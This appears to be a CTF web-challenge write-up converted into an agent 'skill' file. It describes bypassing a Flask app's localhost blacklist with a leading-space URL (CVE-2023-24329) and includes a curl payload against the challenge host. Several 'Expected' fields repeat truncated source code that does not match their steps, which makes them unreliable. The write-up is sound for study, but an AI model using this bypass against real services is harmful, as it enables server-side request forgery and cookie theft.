---
id: challenge-firebird-chan-s-travel-guide-5fd67f
name: Firebird Chan's Travel Guide
description: Solved by: @siunam 7 solves / 736 points Author: @vow Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [firebird chan s travel guide, jwt, hkust firebird ctf competition 2025, firebird, chan, travel, guide]
tools: [curl, python, strings, file]
artifacts: [.zip]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-9d4fc6ca1792
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Firebird Chan's Travel Guide

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-9d4fc6ca1792.json` (`TECH-C5058BE765CA280E`)
**Source validation:** `imported`

## When to use

- Firebird Chan's Travel Guide
- jwt
- HKUST Firebird CTF Competition 2025

## Steps

### 1. Enumeration

Index page: Hmm... Nothing weird in here. Let's read this web application's source code to understand what's going on. In this challenge, we can download a file: After a quick reading, we can have the following findings: 1. This web application is written in Python, with Flask web application framework 2. The POST route /visit simulates a user, which opens a new headless Chrome browser and goes to our given URL Let's dive deeper into the source code! First off, what's our objective in this chall

```bash
┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Travel-Guide)-[2025.01.13|15:13:01(HKT)]
└> file source.zip
source.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Travel-Guide)-[2025.01.13|15:13:02(HKT)]
└> unzip source.zip
Archive:  source.zip
  inflating: Dockerfile
  inflating: env/app.py
  inflating: env/templates/flag.html
  inflating: env/templates/index.html
  inflating: env/templates/visit.html
```

**Expected:** from flask import Flask, render_template, Response, request, abort, make_response [...] import jwt [...] FLAG = os.getenv("FLAG") JWT_SECRET = os.urandom(32) blacklist = ["127.0.0.1", "localhost", "0.0.0.0"] [...] @app.route('/flag', methods=['GET']) def flag(): try: if request.remote_addr == "127.0.0.1": if 'jwt' in request.cookies: data = jwt.decode(request.cookies.get('jwt'), JWT_SECRET, algorithms=["HS256"]) if any(host in data['given_url'] for host in blacklist): resp = make_response(render

### 2. Enumeration (command 2)

Index page: Hmm... Nothing weird in here. Let's read this web application's source code to understand what's going on. In this challenge, we can download a file: After a quick reading, we can have the following findings: 1. This web application is written in Python, with Flask web application framework 2. The POST route /visit simulates a user, which opens a new headless Chrome browser and goes to our given URL Let's dive deeper into the source code! First off, what's our objective in this chall

```python
>>> import urllib.parse
>>> 
>>> urllib.parse.urlparse('http://127.0.0.1/')
ParseResult(scheme='http', netloc='127.0.0.1', path='/', params='', query='', fragment='')
>>> urllib.parse.urlparse(' http://127.0.0.1/')
ParseResult(scheme='', netloc='', path=' http://127.0.0.1/', params='', query='', fragment='')
```

**Expected:** from flask import Flask, render_template, Response, request, abort, make_response [...] import jwt [...] FLAG = os.getenv("FLAG") JWT_SECRET = os.urandom(32) blacklist = ["127.0.0.1", "localhost", "0.0.0.0"] [...] @app.route('/flag', methods=['GET']) def flag(): try: if request.remote_addr == "127.0.0.1": if 'jwt' in request.cookies: data = jwt.decode(request.cookies.get('jwt'), JWT_SECRET, algorithms=["HS256"]) if any(host in data['given_url'] for host in blacklist): resp = make_response(render

### 3. Exploitation

Armed with the above information, we can get the flag via sending a POST request to /flag with parameter url= http://127.0.0.1/flag. By doing so, the parsed hostname will be an empty string, which passes the blacklist check. Then, the headless Chrome browser will go to http://127.0.0.1/flag. After Chrome's URL normalization, the URL will be http://127.0.0.1/flag, which means the bot has the flag cookie, and the cookie will be rendered to us. Flag: firebird{wow_CVE-2023-24329_challenge_very_cool_

**Expected:** ┌[siunam♥Mercury]-(~/ctf/HKUST-Firebird-CTF-Competition-2025/Web/Firebird-Chan's-Travel-Guide)-[2025.01.13|16:30:05(HKT)] └> curl -X POST http://phoenix-chal.firebird.sh:36007/visit --data-urlencode 'url= http://127.0.0.1/flag' [...] [[{'domain': '127.0.0.1', 'httpOnly': False, 'name': 'cookie', 'path': '/', 'sameSite': 'Lax', 'secure': False, 'value': '<REDACTED_FLAG>'}, {'domain': '127.0.0.1', 'httpOnly': False, 'name': 'jwt', 'path': '/', 'sameSite': 'Lax', 'secure': False, 'value': 'eyJhbGci

## Placeholders to review

`HKUST`, `HKT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
